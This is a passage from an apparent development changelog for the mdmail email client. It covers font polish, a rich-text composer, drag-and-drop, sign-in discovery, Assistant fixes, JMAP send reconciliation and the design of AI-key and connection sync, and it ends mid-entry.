- Merged origin/main `4ca39bc` (v34-htmlcard) as `45100b3a`; CHANGELOG.md and PLAN.md kept both sides. Windows passed 2,271 unit tests and both integration tests with 44 ignored. The release built with zero warnings, and the privacy check passed.

## v35-fontpass — polish font pass

- Compared Bulwark’s Tailwind and CSS with the approved desktop mockups. The [mismatch table and toolkit requests](docs/mockups/v35-fontpass.md) record sizes, weights, leading and spacing by view.
- mdmail now scales caption and secondary type, wraps the reader subject on narrow panes, and gives larger type space in the sender header, composer, Settings heading, contact profile, Files and confirmation cards. Calendar chips and timed events fit their available height. Assistant controls align their label and icon on the same centre line.
- Review pairs are in `../review/img/v35-fontpass/`. Chrome and mdmail run on unswitched private desktops with an isolated mockups demo profile. The dedicated reader probe exercises 200% text at 520 × 520. Windows system High Contrast was left at the host’s setting.
- Windows passed 2,271 unit tests and both integration tests, with 43 ignored. The release build emitted zero warnings. All 256 probes across 30 review screens and 42 probes across 12 adjacent reader and responsive screens passed in light and dark, with no focus changes.
- Merged `3c9477c9`. Form, Menu, Table and dialog control scaling are deferred under S-fontSize. Selectable-text line height is the active toolkit request. The merged release built without warnings, and Windows passed 2,271 unit tests and both integration tests, with 44 ignored.
- The merged build passed all 298 probes across 42 light and dark screens on unswitched private desktops. The review pairs and reports are in `../review/img/v35-fontpass/merge-3c9477c/`.

## v35-pin6

- Pin `mdshared-ui`, `mdshared-app` and the picture crate `mdshared-text` to toolkit main `562bbfb`.
- The composer’s AI writing help uses the toolkit popover and returns keyboard focus to the AI button on dismissal. An open language list, edit menu or IME composition handles its own Escape first. An outside press dismisses the card without acting on the control underneath.
- The Assistant transcript uses the toolkit Feed for variable-height rows and follows streaming at the bottom. A growing row with keyboard focus keeps its position, and incoming approval cards still scroll their controls into view.
- Keep Reveal and the app’s reader and conversation priming. Windows Graphics Capture returned `0x80070057` on the unswitched private desktop, including when the recorder thread was attached there. Two earlier guarded recordings were stopped when the demo window briefly entered the foreground. There is no valid 44-trial comparison for #239. Ask 7 (#254) is for the next pin.
- Toolkit audit. Existing Parley text now visibly leans when it needs synthetic italic (#238), with the same layout advances. #225 shares the mixed-checkbox mark and toggle rule with the new table header check. #256 documents the Windows BitBlt limitation without changing the result or the Copy verification. The rich editor pieces, point-aware file drop, and new drawing options are available for their own lanes.
- On Windows, 2,271 unit tests and both integration tests passed, with 43 ignored. Light and dark review captures are in `../review/img/v35-pin6/`.

### Merge at 3c9477c

- The Assistant gear opens a toolkit Popover for the current AI service and, where available, effort. It links to Settings → AI for provider setup. Escape closes a nested list before dismissing the popover, and dismissal restores keyboard focus to the gear.
- Retain the toolkit pin at `562bbfb` and the default Reveal behavior. The flash recorder was not run in this round. Private-desktop captures are in `../review/img/v35-pin6/merge-3c9477c/`.

### Merge at 42f4be7

- Keep the Assistant provider box, context label and Actions font metrics from the font pass alongside the settings Popover and transcript Feed. Both lane probe sets run on private desktops. Review captures are in `../review/img/v35-pin6/merge-42f4be7/`.

## v35-rich2

- Add an opt-in formatting toolbar and rich-body keyboard shortcuts for bold, italic, underline, strikethrough, inline code, links, headings, lists, list nesting, block quotes, and clear formatting. Use the existing editor history for one undo step per action, including pending marks at a caret.
- Lay out headings and list and quote gutters around the toolkit block. Use the same position for hit testing, find, spelling, the IME, and the toolkit high-contrast selection. Plain text mode hides the formatting controls.
- Save and send through the existing Bulwark-compatible HTML and JMAP multipart exporter. Preserve heading levels, explicit marks on links, list nesting, and soft returns on HTML round-trip. The plain-text alternative includes a contiguous link's destination once.
- Rich paste, pictures, signature editing, and broader formatted-draft import remain in later lanes.

- The full Windows suite passed 2,372 unit tests and two integration tests, with 47 ignored. The release built with zero warnings and passed parity validation. All 104 probes passed across 16 light and dark private-desktop captures in ../review/img/v35-rich2/.

### Formatting review follow-up

- Backspace at the start of a heading, quote, or list item removes one level of formatting. Tab and Shift+Tab adjust list nesting. Ctrl+Shift+F1 through F3 apply the three heading levels, F4 clears formatting, and F5 restores body style with the same modifiers.
- With `MDMAIL_RICH_COMPOSE=1`, Drafts and crash recovery reopen formatted bodies the rich surface supports. Saved drafts with authored formatting retain HTML even when sending in plain text is preferred.
- List normalization preserves nesting through Enter and rich text edits. Indent carries descendants, headings retain their three sizes and empty line, and table cells keep heading text in the cell. Clear Formatting retains links, moving the caret drops unapplied mark history, and the link dialog uses field timers.
- In the plain composer, HTML signatures leave ordinary body edits and the send/save format unchanged. The editor maps positions after displayed link targets and through soft returns. If an edit cannot keep its formatting, it retains the typed text and Undo, preserves unaffected blocks where possible, and shows a note. Disabled list shortcuts leave Tab available for focus navigation. Existing safe signature and draft links survive import and export. The link editor creates HTTP, HTTPS and mailto links, and accepts bare hosts with ports and email addresses.
- Folded quote boundaries determine signature offsets even with trailing newlines. The plain composer verifies every restored or merged document against the visible textarea and rebuilds it from the typed text if they differ. Undo and Redo carry the formatting snapshots through plain fallback edits. Drafts retain explicit trailing paragraphs from the composer and keep MIME parts referenced by body links through save, send, and recovery.
- Recovered HTML keeps its draft representation and respects the send preference unless the body requires inline parts. Draft and signature links share an allowlist, with the stricter link policy inside quoted originals. Fragment links keep a clean plain-text label. Tab and Shift+Tab follow the toolbar's selected block range and move focus when nesting cannot change.

### Default composer isolation

- With `MDMAIL_RICH_COMPOSE` unset, the default composer uses the `dfca648` editing and send/draft forms. The golden corpus compares 37 cases against the preserved baseline. It covers signed editing and recovery, forwards, stylesheet and conditional-comment CIDs, URL punctuation, and preformatted table cells. Recovery cases include an invalid inline part and a signature link alongside literal CID text. The source and fixture hash are recorded in `tests/fixtures/compose-dfca648.generation.log`.
- The opt-in path owns the stronger visible-text checks, per-step rich snapshots, linked MIME files, formatted draft reopen, and relaxed draft/signature link rules. Fold and unfold change quote state. A file moves to the attachment row when its last link is removed, and Undo returns a file that is still attached to its link. Retained MIME parts require HTML on send.
- Separate follow-up from main `dfca648`: a selection spanning only a paragraph separator has no selected runs. Main's mark intersection therefore assigns bold, italic, underline, strike, and inline code to replacement text when joining lines in an HTML reply or a recovered formatted draft. The flag-off replacement keeps that behavior for equivalence.
- Separate follow-up from main `dfca648`: open a quoted original with formatted HTML and CID images, delete the entire open quote, then use native Undo. Undo restores the visible words but loses the original quote HTML and inline MIME parts. Investigate quote restoration in `src/ui/composer.rs` and `src/rte/model.rs`.
- In opt-in mode, paragraph edits keep surviving inline images and folded quote blocks. Fold Undo and Redo use per-step quote anchors independently of the formatting snapshot budget. Native Undo, Redo, Save and Send flush pending edits. Typing in unformatted text or one formatting run above a large quote defers full synchronization while the quote and formatting boundaries stay intact.
- Explicit attachment removal belongs to the draft. Body Undo and Redo preserve this decision. A re-added file can restore its CID when its name, blob, and size identify one original part. Serialization removes links to deleted parts. Parked uploads recompute the body and missing-file warning with the same draft attachment state as the active composer.
- Recovery records the writing session's mode. Default-origin entries and unmarked entries with the rich flag off use the legacy path. With the flag on, unmarked entries use partial recovery when legacy cannot retain usable parts or bind CID references. Rich-origin entries decode CIDs consistently from import through JMAP regardless of the current flag. Partial recovery keeps usable parts, removes dangling references from HTML and the plain-text alternative, and warns about missing blobs. An incomplete record leaves the server draft intact.
- In opt-in forwards, a source attachment with an inline reference is copied once and emitted as a regular attachment whenever its inline part is absent, including plain-text forwards.
- A draft-only header preserves rich origin and which inline parts also have explicit attachment rows. Drafts restores a matching parked rich composer before reopening the saved copy. Inline filenames participate in the rich autosave key. Typing at the end of a link label is allowed while the generated address remains protected.
- Rich drafts serialize significant whitespace for lossless reopen. Quoted image paragraphs keep genuine blank lines. The composer reports quote-prefix normalization and protects generated link addresses across paragraph and table boundaries.

## v35-rich1

- Pin mdshared-ui, mdshared-app and mdshared-text to toolkit `3166581`. The host keeps default Reveal and picks up #254.
- `MDMAIL_RICH_COMPOSE=1` opts new paragraph drafts into `richtext::block`. `rte::Editor` owns edits and undo. A plain projection supplies find, spelling, Smart Compose and writing help. Quotes, CID images and protected signatures use the existing composer. The default is the existing composer.
- The new body uses one toolkit geometry for paint, hit tests, selection and IME. Cross-paragraph IME preedit uses a temporary joined layout. Escape leaves the original selection and a commit is one undo step. Both composers send the current candidate rectangle on every frame.
- Windows hand check for both bodies: Japanese IME and Pinyin conversion, commit and cancellation, selection over a paragraph break, candidate placement after arrows/wheel and a DPI change, and dead keys and Win+. emoji. Flash recording is arranged separately by the owner.
- Windows passed 2,275 unit tests and both integration tests, with 44 ignored. The release built without warnings. All 72 light and dark probes passed across the opt-in and default composers on unswitched private desktops. Keyboard selection, editing, Undo and Redo, Find, and the outgoing body passed in both modes. Review pairs are in ../review/img/v35-rich1/.
### Review and merge from df1c8c3

- Keep reopened and recovered drafts in the default composer. The opt-in editor projects its displayed bytes directly to Find, spelling and writing help, including linked Turkish text. Discarding preedit during an edit, body replacement or reload also cancels native composition.
- Extend double-click and triple-click selections by whole words or paragraphs. Reveal the caret again after row measurement. Keep the default composer's native IME focus while a menu opens or a busy state hides the caret.
- Support Shift+Insert paste, Ctrl+Insert copy and Shift+Delete cut in the opt-in body. Oversized clipboard text leaves the selection intact and shows a note. The current toolkit omits Insert from reduced key events, so the host's raw key hook supplies the two Insert shortcuts.
- Windows passed 2,293 unit tests and both integration tests, with 44 ignored. The release built with zero warnings. All 92 light and dark probes passed across 16 unswitched private-desktop captures. Reports are in ../review/img/v35-rich1/review-follow-up/.

### Merge at ac4c750

- Merged nested tags and retained the reader-only #239 opt-out during Assistant drag-resize. Windows passed 2,303 unit tests and both integration tests, with 44 ignored. The release built with zero warnings. All 142 probes passed across 28 private-desktop captures in ../review/img/v35-rich1/merge-ac4c750/.

### Merge at cee42bc

- Merged the reader card skeleton, link targets in text fallback and writing-help focus fixes. Closing or parking a draft tears down the writing-help scope before the rich body cancels IME composition. The reader keeps the #239 opt-out during Assistant drag-resize.
- Windows passed 2,310 unit tests and both integration tests, with 44 ignored. The release built with zero warnings. All 134 probes passed across 18 light and dark captures on unswitched private desktops in ../review/img/v35-rich1/merge-cee42bc/. The toolkit frame note uses the saved default Reveal open and close trials.

### Merge at ab3ed96f

- Integrated the off-domain sign-in review and saved sign-in lifecycle fixes. The login worker still verifies the account before offering live draft recovery. Reopened drafts use the default composer, and the reader keeps the #239 opt-out during Assistant drag-resize.
- Windows passed 2,317 unit tests and both integration tests, with 44 ignored. Private-desktop review captures go in ../review/img/v35-rich1/merge-ab3ed96f/.

## v35-explorer — G-102

- Explorer drops use client coordinates to reach the composer, a parked draft chip, or the Files folder under a row or tile. A drop elsewhere in Mail opens a draft when the composer is closed. With no client point, an open composer takes priority. Otherwise the current view supplies the default.
- Attach and Explorer share the upload and its completion. A dropped image is an attachment. Files keeps its conflict review. Calendar reviews the first .ics in a drop, and Contacts can review several .vcf files together. Folders and non-regular files are refused, and the attachment size is checked before reading.
- Window enter and leave highlight the window. The toolkit needs logical client coordinates during external drag-over to highlight an individual target. Reader WebView2 drops use the same router.
- Owner hand check on a throwaway demo profile. Drag a file over the window and leave, then drop over an HTML message, a composer body, an expanded reply and a parked chip. Drop a same-name file into Files and on a folder row and tile, then check the conflict choices. Drop .ics and .vcf files into their views, and check the notes for a folder and an unrelated file.
- Windows passed 2,276 unit tests and both integration tests, with 44 ignored. The release built with zero warnings. All 22 probes passed across 12 light and dark captures on unswitched private desktops. Review pairs and the report are in `../review/img/v35-explorer/`. No live account or native Explorer gesture was used.

### Review follow-up

- Each attachment batch tries all its files. Open and parked drafts report failed filenames with their reasons. A parked upload failure keeps mdmail open during quit, and demo Files reports skipped uploads.
- Windows checks name-surrogate reparse tags on an attribute handle, then opens ordinary data streams for cloud and deduplication filters. WebView2 drops use the child event point and its origin in the app window, with separate hover state for each native surface.
- A refused drop shows a note above the blocking UI. Calendar guards menus, drags, the task overlay and its editor. A positionless drop uses an open composer in any view or the current view's own default.
- Windows passed 2,281 unit tests and both integration tests, with 44 ignored. The release built without warnings. All 24 probes passed across 14 private-desktop captures, including parked-upload quit refusal through window Close. See `../review/img/v35-explorer/review-follow-up/`. The native WebView2 drop and cloud-provider hydration still need hand verification.

## v35-readerfix

- Window focus loss keeps AI writing help open and lets its stream finish. Save-and-close, Close, Discard and Park clear the writing card, its focus scope and its timer immediately. The Assistant gear consumes Alt+Left while its settings are open.
- Expanded HTML cards reserve their reader page before drawing. A reserved card shows the page skeleton until its WebView reveals the body. Other cards use HTML-derived text until space opens. Distinct link targets appear once as “label (url)”.
- Card links, body menus and keys belong to the show that produced them. Screenshot replies must match the request, owner and show before their pixels can be used.
- Toolkit audit for `cc79afc..562bbfb`. `Focus::tab` and `Sections` have identical implementations. Legacy `pop_scope` keeps its previous restoration rule. Returning scopes choose a declared Tab stop and fall back to that stop's former neighbour if it disappears on the next frame. Popover focus loss closes by default, and a consumed dismiss press resets the next click count. The writing card now keeps its state on focus loss and tears down its returning scope explicitly when suspended.
- The range also adds Explorer's opt-in client-point drop batches and applies synthetic italic shear without changing advances. This app keeps the host's default Reveal order. The shared mixed-checkbox mark keeps its geometry and toggle rule. The present result change documents softbuffer's BitBlt limitation. Existing selector, rail, badge, table and information-bar calls keep their prior default appearance. The new rich text geometry and other controls are opt-in, and `mdshared-app` has no runtime source changes in this range.
- Light and dark private-desktop captures are in `../review/img/v35-readerfix/`.

### Merge at ac4c750

- Keep the reader card and writing-help fixes alongside the nested tags tree, tag management and the tag picker’s New tag action. Review captures are in `../review/img/v35-readerfix/merge-ac4c750/`.

## v35-signinfix

- Discovery waits 800 ms after address edits and requires a dot-separated alphabetic TLD of at least two letters. An edit cancels queued probes and makes in-flight results stale. The form awaits an explicit press after an off-domain discovery result. A generic Basic or Bearer challenge at the well-known path needs the same confirmation on subdomains. JMAP session JSON and a same-origin response at the explicit JMAP session path can support automatic continuation within the email domain.
- Manage accounts offers confirmed removal of the legacy profile's accounts and session credential entries after the fresh-start move completes. Removing a current-format secondary OAuth account attempts revocation after committed local erasure, against the saved grant's provider. Legacy cleanup only erases the two legacy entries.
- Fresh-start backup and rollback problems show a one-time note with the profile path. A later successful move writes the normal receipt. Upgrading pins the existing vault namespace in the profile folder. Newly initialized profiles receive a random ID, including if a fresh profile takes the old location of a moved profile.
- The sign-in and restore workers load credentials, wait for the refresh lock, commit the vault and read the inventory before posting the account view. Cancellation stays responsive up to the point where the worker claims the commit. Settings inventory checks also run on workers.
- Windows passed 2,288 unit tests and both integration tests, with 44 ignored. The release built with zero warnings. All eight probes passed across four light and dark private-desktop captures without taking focus. The off-domain fixture stayed on the form after the first press. Review images are under `../review/img/v35-signinfix/`.
- Merged origin/main at `cee42bc` and kept both documentation entries. The merged Windows run passed 2,305 unit tests and both integration tests, with 44 ignored. The release built with zero warnings. All eight private-desktop sign-in probes passed across four light and dark captures. Review images are under `../review/img/v35-signinfix/merge-cee42bc/`.

## v35-aifix — Assistant read-only review follow-up

- Read and inspect attachment text with the same charset decoder. Oversized, unreadable, and unsupported archive or document attachments require the composer. Tool output decodes encoded headers and redacts HTML source before publication and clipping.
- Folder deletion keeps memberships outside the reviewed tree and moves messages without another folder to Trash. Undo restores the original memberships and recreates deleted source folders as needed. Undo of a cross-account copy moves the copy to the destination account’s Trash.
- Undo cards and their reviewed memberships survive a closed panel or a new chat. A state mismatch only discards unconfirmed entries for its own batch. Tool preparation ignores model parameters beginning with an underscore.
- The lane starts at `df1c8c3`. The full Windows suite passed 2,289 unit tests and two integration tests, with 44 ignored. The release built with zero warnings.
- All 46 probes passed across 14 light and dark captures. Both Chrome and mdmail launched on unswitched private desktops, and mdmail never took the foreground. The report and composites are under `../review/img/v35-aifix/verified/`.

### Merge of cee42bc7

- Kept the upstream reader and nested-tag notes alongside the Assistant safety notes in PLAN and the changelog. The composer merge keeps redaction and the writing popover's focus-loss behavior.
- Post-merge Windows verification passed 2,306 unit tests and two integration tests, with 44 ignored. The release built with zero warnings.
- All 12 writing help, Assistant settings and Undo history probes passed across six light and dark captures on unswitched private desktops. The report and composites are under `../review/img/v35-aifix/merge-cee42bc7/`.

### Merge of ab3ed96f

- Kept the sign-in review and saved-account lifecycle notes alongside the Assistant safety work and the previous merge record.

## v35-mailfix — Interrupted mail, guarded Undo, and calendar splits

- Record the Email or EmailSubmission state before a mail operation. A known pre-dispatch rejection allows retry. Draft creation reconciles by Message-ID and Drafts membership, using a changed state or two minutes between confirmed absences. Submission reconciliation requires a successful query and a changed submission state before treating a still-draft copy as unsent. Restore follows the same rules.
- Keep the only send copy as the composer's draft. When there is an original, remove an unchanged temporary copy only after checking both drafts against the same fresh Email state. Retry queued old-draft retirements after a replacement is acknowledged.
- Undo plain Delete and Archive against the exact memberships recorded by the forward write, including dated Archive folders. Retry the conditional Undo after a state conflict and count messages that moved in the meantime.
- Compare a calendar split successor by the written event fields and normalized recurrence. Clear the split journal when the create was definitely refused. Require a full match before removing a successor.
- In the loopback create/read probe, Stalwart added `created`, `updated`, `version`, `id`, `isDraft`, `isOrigin`, `mayInviteSelf`, `mayInviteOthers`, `hideAttendees`, `metadata`, and `privateMetadata`. Finish split succeeded after the create reply was discarded. Keep original also passed, and Alice and Bob's calendar and event IDs matched their starting snapshots.
- Full suite passed 2,290 tests. Three additional loopback tests passed and restored Alice and Bob, including a held submission with a dropped acknowledgement. The release build produced no warnings.
- All 12 mockshot probes passed across eight light and dark captures on unswitched private desktops. No app window came to the foreground. See `../review/img/v35-mailfix/report.md`.

### Editor and settings follow-up

- Merge origin/main at `cee42bc` in the same commit as the review fixes.
- Keep unsaved event and contact editors in memory when the server rejects push, and restore them after the same login signs in. A pending Calendar scope offers Discard or Cancel before an account change.
- Keep first-occurrence calendar exceptions only where they do not overlap the editor's patch. Read contact group references in pages before merging, and keep only known retired settings in the opaque sync data.
- The merged suite passed 2,310 tests. The loopback calendar split passed and restored Alice and Bob's fixture data. The release built without warnings.
- All 18 visual probes passed on eight private-desktop captures. The light and dark interaction probes also passed for scope cancellation and discard, same-login restoration, and the different-login discard note. See `../review/img/v35-mailfix/follow-up/`.

### Merge at ab3ed96f

- Keep main's sign-in worker and restore the editor view after the worker installs the account. Preserve the keyboard target in the restored contact or event editor.
- The final merged suite passed 2,317 tests. Four loopback Stalwart checks passed and restored Alice and Bob's fixture data. With one object per get, the contact merge retained the referenced card and left the group unchanged. The release built with zero warnings.
- All 26 visual probes passed across 12 private-desktop captures. Both editor interaction runs passed. See `../review/img/v35-mailfix/merge-ab3ed96f/`.

### Merge at 2d79427b

- Integrate the fetched Assistant follow-up alongside the verified sign-in and archive fixes.
- The full suite passed 2,325 tests. Four loopback Stalwart checks passed and restored Alice and Bob's fixture data.
- The release built with zero warnings. All 28 visual probes passed across 14 private-desktop captures, and both editor interaction runs passed. See `../review/img/v35-mailfix/merge-2d79427b/`.

### Send recovery review follow-up

- SMTP queuing can precede Stalwart's submission record, and Stalwart may already have read the Email before deletion. Stop automatic status checks after two minutes and keep uncertain deliveries in the journal. With a verified recovery entry, save a separate draft before conditionally removing the send copy, then query again. A missing record and copy still leave delivery unconfirmed. An explicit cancellation lets the composer reuse its draft.
- A bare 503 stays ambiguous even with Retry-After. A refusal clears unscoped send journals. Scoped retries finish guarded cleanup before making another temporary copy. Draft creation requires a known write state, and the Drafts scan can reconcile a missing header index.
- Keep Original can remove a split successor after a lost reply when only Stalwart's default properties differ. Rejected-session editor changes stay in memory under their login when another account signs in.
- Merged fetched main at `ba68d78f`. The full suite passed 2,345 tests. Four loopback Stalwart checks passed and restored Alice and Bob, including stale submission and Email write conditions and both choices after a lost calendar create reply.
- The release built without warnings. All 26 visual probes and both interaction runs passed on private desktops. See `../review/img/v35-mailfix/fable2/`.


### Final send reconciliation review

- An unconfirmed submit leaves the composer available for editing and parking. Reopening the saved draft retains its unresolved send. Sending another copy requires approval for that exact earlier operation. Unscoped actions can run again after reporting unconfirmed delivery.
- Replay a pending create with the same payload, Message-ID and Email state. Resolve a state mismatch by looking for the original Message-ID. Older operations without a recorded payload remain lookup-only.
- Adopt the recovery draft or retire its unchanged version when another copy is known to exist. If delivery raced removal of the send copy, warn that there may be no copy in Sent.
- Fetched main at `ba68d78f`, already included in the branch. The full suite passed 2,348 tests. Six live Stalwart tests restored Alice and Bob, including parking and reopening after an unconfirmed submission. Stalwart rejected the late original create with `stateMismatch` after the replay committed. The live case covers a request arriving with stale state, while concurrently admitted requests still depend on the server's write isolation.
- The release built with zero warnings. All eight light and dark probes passed on private desktops with no focus change. The resend probes checked that Enter cancels and the explicit action sends one copy. See `../review/img/v35-mailfix/fable3/`.

## v35-pin7 — toolkit 732ec70

- Built from main 4ee30a7. The three Cargo packages share toolkit revision
  732ec70cbe89907558abc9752dc369370b9f55d9 so the host, painter and text types come from the
  same checkout.
- #261 makes rich carets and movement results extensible. The composer already accepts unknown
  movement results and reads the affinity without an exhaustive match. It uses logical Home and
  End within a visual line, with visual Left and Right. The RTL test and both desktop probes
  exercise these actions. Bidi seams and inline box direction also improve in shared layout,
  including ordinary single-line fields. The rich cache now evicts superseded block revisions.
- #266 keeps plain Reveal for the reader and conversation cards, with the existing single-reader
  frame opt-out during Assistant splitter drags. Exposed strips and SWP_NOCOPYBITS belong to
  RevealWithStrips, which mdmail does not request. Map or clip failures report reveal_ok=false,
  and a no-damage expose repeats the last frame number. The code confirmation already ignores
  repeated frames, and the Assistant keeps visible repeats out of its timing decisions.
- #253 uses the host's per-frame frost key, rbox_a_over_chrome and over_chrome_ink for Settings
  category hover. Stacked fills now composite alpha too. Plain icons and text retain ClearType on
  opaque and keyed pixels and use grey edges over partly transparent pixels. The offline frost
  probe composites light and dark Mica samples without requiring native focus.
- Other changes since 3166581. BarPointer consumes the release of a thumb that vanished during
  the drag. Calendar import already forwards release and capture loss, and both large import
  probes exercise the bar. Sheet hit testing follows a held card press past its edge, hatch
  bounds use wider arithmetic, and rail outcomes are extensible. mdmail has no direct calls to
  these changed paths. Search styling, form Show/Hide and trailing buttons, thin progress
  outlines, the timeline and #255 RichView are opt-in. Existing form fields keep their current
  keyboard and masking defaults. mdmail still calls draw_progress, whose defaults are unchanged.
  The range has no changes to toolkit Focus, Sections or mdshared-app runtime code.
- Foreground timing remains pending owner approval. tools/flicker/pin7_compare.py drives the two
  release executables via the demo port and reuses v35-webflash a1f81418 toggle scoring and the
  flash-254 exposed-strip scorer. It queries native child rectangles for the two releases,
  which do not include the experiment's automation command. The run uses 22 trials per palette
  per gesture and per build (44 each for open, close and resize), 1280 × 800 at 96 DPI. Budget
  about 4–6 minutes including scoring and allow several GB for the raw PNGs.

### pin7 review follow-up

- Restored the Settings hover radius and tested the transparent corner in both frosted palettes.
  Offline strips show the label leaving and returning to ClearType at the fade endpoints. After
  subtracting the local fill, sampled endpoint steps peak at 50 levels on the light strip and
  46 on dark. Sampled interior steps are at most 3. The review leaves that toolkit behavior as-is.
- Added editor Home and End coverage for a mixed-direction middle line with a trailing run in
  the other direction, in both paragraph directions. End excludes the line break.
- The recorder saves resize app frames under the same demo screenshot root as toggles and
  moves the closed resize batches to the flash-254 layout. Its private mode exercises the TCP
  gestures, child geometry and app-frame files without WGC.
- Both saved Wry + Reveal datasets were rescored with the same a1f81418 before/after WGC
  references and latest in-window app draw, then the published matrix-01 native upper-right
  strip check. The original 21/22 main-light wrong-origin count included unchanged native
  layouts. The common gate yields 3/22 on main light and 5/22 on matrix light. Matrix light
  and dark together reproduce 9/44 wrong-origin, 11/44 translated and 6/44 blank opens.
  The pin7 follow-up did not start a new visible capture.

## v35-pin8 — toolkit 266a94c

- All three Cargo pins use 266a94c8fff01f20e28bfc759bc1a66424d6442e from toolkit main.
- #265 pairs dismissal with the button that caused it. Both writing help and the Assistant gear
  use Popover::on_event, which routes the button and forwards a release while the popover is
  closed. The Settings shell forwards event repeat to Form::key_with_repeat and lets the form
  dismiss its own combo, choice and colour popups. Combo and suggestion replacement undo takes
  its selection from the toolkit.
- #247 uses Windows Highlight and HighlightText for plain reader messages and cards, the rich
  composer through the block background and selected text passes, plain text areas, and the
  text fields mdmail draws. App-framed fields retain the toolkit frame and repaint only the
  selected text band in high contrast. Toolkit-owned Form fields, number and combo controls,
  token fields, menu filters, palette query fields, property-grid values, and date/time/colour
  picker fields still use the toolkit's old blend. The pixel test uses both toolkit contrast palettes.
- #246 marks model rows as checkboxes with model codes, resets marks on ordinary switches and
  applies redacted status in the form after row loads. #243 puts Show/Hide and Test connection
  on the API-key row, retaining password semantics even while visible. The test button checks
  the unsaved draft through the provider, with redacted progress and results on the row.
  The pinned Save bar keeps its separate feedback.
- #257 adds RichView host routing and timers. Assistant transcript selection is deferred to
  slice F. The reader still keeps child order during splitter drags and uses plain Reveal.
- #263 adds row-identity checks for asynchronous submenu results. Cross-account copy now
  checks the requested row id and path as well as menu generation. Narrow property grids
  keep lead icons within the label column. Contacts uses the toolkit's grid. TextMetrics
  and RowMetrics constructors are additive. The Cargo profile and Unix confinement fixes
  are outside mdmail's updater and process paths.
- 2,358 Cargo tests, a warning-free release build, the parity check and 38 probes on 16 private
  desktop screens passed. Native Windows contrast was outside the harness. Both toolkit contrast
  palettes passed the offline reader selection test.

### Pin8 review follow-up

- M1 consumes the form control action before applying text and commits a focus change at release
  or cancel. That preserves the original click when the text edit rebuilds the form.
- M2 and L7 protect multi-line drafts and Settings search from held Escape. The TextArea test
  routes the repeated key through the toolkit before checking the app guard.
- L3 gives completed provider feedback six seconds. The API-key re-entry warning stays visible
  during feedback, and the original help returns after expiration.
- L4 repaints selected reader text only for lines inside the active painter clip. L5 shares the
  Windows selection pair for one draw and skips the native color query in normal contrast.
- Fetched and merged origin/main at 86ad5e13, which was already included. The full 2,364-test
  suite, warning-free release, parity check, and 26 probes across 12 private-desktop screens passed.

## ai-key-sync — AI keys and device sync review fixes (R3, R9, R10; R11 designed only)

- R3: `save_v2` deleted the legacy `ai-openai-key` / `ai-anthropic-key` slots on every save. It now
  does so only in the one-time migration (the file has no `connections` array yet). A key that
  arrived by key sync while Assistant sync is paused here is no longer deleted by an AI save, so
  key sync no longer spreads the deletion.
- R9: the device-sync `Status` has `keys_ready` (the last sync opened or created the key envelope,
  with no key error). An `ai.c.<id>.key` row is "Synced" only when key sync is on, not paused for
  keys, and `keys_ready`; otherwise "This device". Other AI rows follow the Assistant section.
- R10: `ai_dirty` still ignores the key binding's origin and slot, but now keeps whether the key
  was typed (`Entered`), so typing the same key again to re-bind it to its address is an edit.
- R11 (not built; the sync format would change). `connections` is one `Shape::Value` record, so
  per-connection merging needs the per-item `Set` machinery. Design: add a block
  `assistant/connectionItems`, a `Set` keyed by connection id (the item id is already
  `digest(id)`), with `Record` tombstones for removed connections; keep writing the whole
  `assistant/connections` array unchanged for older builds. A new build reads the item block; when
  the old block's record is newer than every item record it treats that as a whole-array edit by an
  older build and diffs it into per-item records. First contact seeds the items from the array.
  `apply`/`apply_sync_settings` need a list-valued assistant field applied by id (not a before/after
  whole-value compare), and `key_slot_set` must treat a tombstoned id as removed. Mixed versions:
  an older build ignores the new block (unknown blocks are kept in the document) and goes on
  syncing the array as today, so nothing is lost or corrupted, but its edits conflict as before.
  Two caveats for whoever builds it: (a) a new build must write `assistant/connections` from the
  merged items, so the array never lags them; (b) turn an older build's whole-array write into
  per-item records by a three-way diff against the array record it replaced, not against the
  current items (otherwise an item edited here since is reverted).

## ai-connections-merge — AI connections sync by connection id (R11)

- Built as designed under ai-key-sync R11, both caveats in. `assistant/connectionItems` is a
  `Shape::Set` block (`Source::Assistant("connections")`, item id `digest(id)`) and replaces the
  `Shape::Value` `assistant/connections` block in the snapshot. In `worker::sync`, on the document
  as read: `reconcile_connections` (a list record newer than every item record, or no items yet,
  is three-way diffed against the live items, which are what it replaced, and merged in with the
  list's stamp); then this device's edits; then `publish_connections` writes the list from the
  merged items (the document's order, then additions) with the newest item's stamp, never older
  than the record it replaces. A local edit not yet synced is not in the items, so an older
  build's write cannot revert it.
- Apply: `config::connections_by_id` applies by id; a connection changed here during the sync
  keeps this device's version, and the applied baseline records it as read, so it goes out next.
  The whole-list baseline is kept too (for a downgrade). `carry_connection_baseline`: a profile an
  older build synced gets a per-item baseline from it (see review fix 1).
- Removal vs edit: the later change wins, as in every synced list (a tombstone is a record with
  its stamp). Keys: `key_slot_set` returns the entries of tombstoned connections as removed (out
  of the snapshot, so a tombstone syncs; deleted in `persist_keys` whatever the envelope holds),
  only while Assistant sync is on here. `revived_connections` (a document tombstone this device's
  edit overrode, or this device's removal that lost) feeds `keep_revived_keys`: the removal's key
  tombstone gives way to the envelope's live key, else this device's key with the sync's stamp.
- Mixed versions: an older build ignores `connectionItems` (kept in the document), reads and
  writes the whole list as before; its writes are merged per connection, but a write from a stale
  list still reverts connections it had not seen change (as before R11).
- Review fixes. (1) The carry runs once the document is read (`needs_connection_baseline` holds
  the connections' edits back until then): the local list when it matches the whole baseline,
  else the document's list when that is the one last applied (exact three-way base), else edited
  in full as before. (2) `reconcile_connections` never turns a tombstone live again, and a removal
  it reads from a whole list is stamped `<device>/list` (old builds copy records as they are), which
  `removes_key` exempts from key removal. Chosen over remembering this sync's removals: every
  other device sees the tombstone in later syncs, so only a mark on the record keeps the key
  everywhere. A real removal on an older build deletes the key there and sends its own key
  tombstone; a stale list's removal leaves the key in keystores and the envelope (an orphan,
  harmless). (3) `keep_live_connection_keys`: a key tombstone older than the connection's live
  record gives way to this device's key (covers keys locked during a revive). Known gap: after a key is
  cleared, any later edit of that connection on any device lets a device that has not synced
  since (and still holds the key) send the key back. `persist_keys` deletes a removed connection's key only when
  `config::named_key_slots()` after apply no longer names it, so an edit made during the sync
  (between `Snapshot::read` and apply) keeps it, and the next sync revives the connection with
  it. (4) The whole baseline is hashed from the saved list (`config::sync_settings`) in its own
  order when it holds the applied connections. (5) `reconcile_connections` returns unless the
  whole record holds an array.
- Tests: `connection_merge_tests` (pure, the worker's steps per device) and `real_sync_tests`
  (two installations taking turns through `worker::sync` against a fake Files account, each with
